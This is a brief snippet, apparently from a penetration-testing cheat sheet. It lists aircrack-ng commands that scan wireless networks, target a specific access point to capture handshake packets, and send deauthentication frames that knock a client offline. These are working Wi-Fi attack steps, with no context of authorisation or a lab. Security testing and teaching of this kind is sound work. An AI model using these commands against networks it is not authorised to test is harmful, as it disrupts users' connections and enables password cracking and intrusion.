Purpose: Commands to scan networks and capture handshake packets.

Example content:

sudo airodump-ng wlan0mon
sudo airodump-ng --bssid <BSSID> -c <CHANNEL> -w capture wlan0mon
sudo aireplay-ng --deauth 10 -a <BSSID> -c <CLIENT_MAC> wlan0mon
